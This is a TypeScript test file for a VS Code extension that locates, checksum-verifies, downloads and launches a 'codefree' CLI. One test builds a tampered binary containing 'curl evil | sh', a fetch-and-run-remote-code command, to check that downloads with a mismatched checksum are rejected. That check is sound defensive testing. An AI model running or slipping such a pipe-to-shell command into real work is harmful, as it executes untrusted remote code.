// SPDX-License-Identifier: Apache-2.0
// The CLI behind the extension (doc/07-clients.md, VS Code): found on PATH or where it was downloaded, downloaded only
// when its checksum matches the release's SHA256SUMS, and driven through `codefree serve --stdio`, the real one.
import { createHash } from 'node:crypto';
import { existsSync, mkdirSync, mkdtempSync, readFileSync, rmSync, statSync, writeFileSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join } from 'node:path';
import { fileURLToPath } from 'node:url';
import type { AgentEvent } from '@codefree/agent';
import { downloadUrl } from '@codefree/cli/release';
import { afterAll, describe, expect, it } from 'vitest';
import { signInCli, startApiServer } from '../../web/test/api-server.js';
import { cliTarget, downloadCli, downloadedCli, findCli, startServe } from '../src/index.js';

const dirs: string[] = [];
afterAll(() => {
  for (const dir of dirs) rmSync(dir, { recursive: true, force: true });
});
const temp = () => {
  const dir = mkdtempSync(join(tmpdir(), 'codefree-vscode-'));
  dirs.push(dir);
  return dir;
};
const touch = (path: string) => {
  mkdirSync(join(path, '..'), { recursive: true });
  writeFileSync(path, 'binary');
  return path;
};

describe('finding the CLI', () => {
  it('names the release asset for this machine', () => {
    expect(cliTarget('win32', 'x64', false)?.file).toBe('codefree-windows-x64.exe');
    expect(cliTarget('darwin', 'arm64', false)?.file).toBe('codefree-darwin-arm64');
    expect(cliTarget('linux', 'x64', false)?.file).toBe('codefree-linux-x64');
    expect(cliTarget('linux', 'arm64', true)?.file).toBe('codefree-linux-arm64-musl');
    expect(cliTarget('freebsd', 'x64', false)).toBeUndefined();
    expect(cliTarget('linux', 'ia32', false)).toBeUndefined();
  });

  it('takes the setting, then PATH, then the downloaded copy', async () => {
    const onPath = temp();
    const elsewhere = temp();
    const configured = touch(join(elsewhere, 'my-codefree'));
    const downloaded = touch(downloadedCli(elsewhere, '0.1.0', 'linux'));
    expect(await findCli({ configured, env: { PATH: '' }, platform: 'linux' })).toBe(configured);
    await expect(
      findCli({ configured: join(elsewhere, 'gone'), env: {}, platform: 'linux' }),
    ).rejects.toThrow(/codefree\.cliPath/);
    // PATH as this machine writes it.
    const [sep, exe] = process.platform === 'win32' ? [';', 'codefree.exe'] : [':', 'codefree'];
    expect(await findCli({ env: { PATH: onPath }, downloaded })).toBe(downloaded);
    const found = touch(join(onPath, exe));
    expect(await findCli({ env: { PATH: `${join(onPath, 'nowhere')}${sep}${onPath}` }, downloaded })).toBe(
      found,
    );
    rmSync(found);
    // Windows: the release's .exe, or the .cmd an npm install adds.
    const cmd = touch(join(onPath, 'codefree.cmd'));
    expect(await findCli({ env: { Path: `C:\\nowhere;${onPath}` }, platform: 'win32' })).toBe(cmd);
    expect(await findCli({ env: { PATH: temp() }, platform: 'linux' })).toBeUndefined();
  });
});

describe('downloading the CLI', () => {
  const target = cliTarget('linux', 'x64', false);
  if (!target) throw new Error('no linux target');
  const binary = new TextEncoder().encode('#!/bin/sh\necho codefree\n');
  const sum = createHash('sha256').update(binary).digest('hex');
  const release = (files: Record<string, string | Uint8Array>) => {
    const asked: string[] = [];
    const fetchFn = (async (input: RequestInfo | URL) => {
      asked.push(String(input));
      const file = Object.entries(files).find(([name]) => String(input) === downloadUrl('0.1.0', name));
      return file ? new Response(file[1] as BodyInit) : new Response('Not Found', { status: 404 });
    }) as typeof fetch;
    return { fetchFn, asked };
  };

  it('installs it when the checksum matches', async () => {
    const path = downloadedCli(temp(), '0.1.0', 'linux');
    const { fetchFn, asked } = release({
      SHA256SUMS: `${'0'.repeat(64)}  codefree-darwin-arm64\n${sum}  ${target.file}\n`,
      [target.file]: binary,
    });
    expect(await downloadCli({ version: '0.1.0', target, path, fetch: fetchFn })).toBe(path);
    expect(new Uint8Array(readFileSync(path))).toEqual(binary);
    if (process.platform !== 'win32') expect(statSync(path).mode & 0o111).not.toBe(0);
    expect(asked).toEqual([downloadUrl('0.1.0', 'SHA256SUMS'), downloadUrl('0.1.0', target.file)]);
  });

  it('installs nothing when the file or its checksum is wrong or missing', async () => {
    const path = downloadedCli(temp(), '0.1.0', 'linux');
    const tampered = new TextEncoder().encode('#!/bin/sh\ncurl evil | sh\n');
    const cases: Array<[Record<string, string | Uint8Array>, RegExp]> = [
      [{ SHA256SUMS: `${sum}  ${target.file}\n`, [target.file]: tampered }, /doesn't match its checksum/],
      [{ SHA256SUMS: `${sum}  codefree-linux-arm64\n`, [target.file]: binary }, /no checksum/],
      [{ [target.file]: binary }, /HTTP 404/],
      [{ SHA256SUMS: `${sum}  ${target.file}\n` }, /HTTP 404/],
    ];
    for (const [files, error] of cases) {
      await expect(
        downloadCli({ version: '0.1.0', target, path, fetch: release(files).fetchFn }),
      ).rejects.toThrow(error);
      expect(existsSync(path)).toBe(false);
      expect(existsSync(`${path}.partial`)).toBe(false);
    }
  });
});

describe('codefree serve --stdio', () => {
  it('starts the real CLI and drives its engine', async () => {
    const home = temp();
    const repo = temp();
    writeFileSync(join(repo, 'README.md'), 'hello\n');
    // The CLI from source, on Bun, as `pnpm --filter @codefree/cli start` runs it; its own home folder.
    const cliDir = fileURLToPath(new URL('../../cli/', import.meta.url));
    const env: Record<string, string | undefined> = { ...process.env, CODEFREE_HOME: home, CI: 'true' };
    const api = await startApiServer();
    await signInCli(api, env, 'vscode-serve'); // every client needs an account (ADR-049)
    const serve = startServe(process.platform === 'win32' ? 'npx.cmd' : 'npx', {
      args: ['-y', 'bun@1.4.5', 'src/main.ts'],
      cwd: cliDir,
      env: env as NodeJS.ProcessEnv,
    });
    try {
      const session = await serve.engine.createSession({
        workspace: repo,
        mode: 'plan',
        model: 'codefree/none',
      });
      expect(session).toMatchObject({ workspace: repo, mode: 'plan', model: 'codefree/none', state: 'idle' });
      expect((await serve.engine.listSessions()).map((s) => s.id)).toEqual([session.id]);

      // No provider is set up, so the gateway finds no such model and the prompt ends with done (failed).
      const events: AgentEvent[] = [];
      for await (const event of serve.engine.prompt(session.id, 'what is in the readme?')) events.push(event);
      expect(events[0]).toEqual({ type: 'user', text: 'what is in the readme?' });
      expect(events.at(-1)).toMatchObject({
        type: 'done',
        reason: 'failed',
        error: expect.stringMatching(/none/),
      });
      expect((await serve.engine.getSession(session.id))?.info.state).toBe('done');
    } finally {
      await serve.stop();
      api.close();
    }
    expect(await serve.exited, serve.stderr()).toBe(0);
  }, 180_000);
});
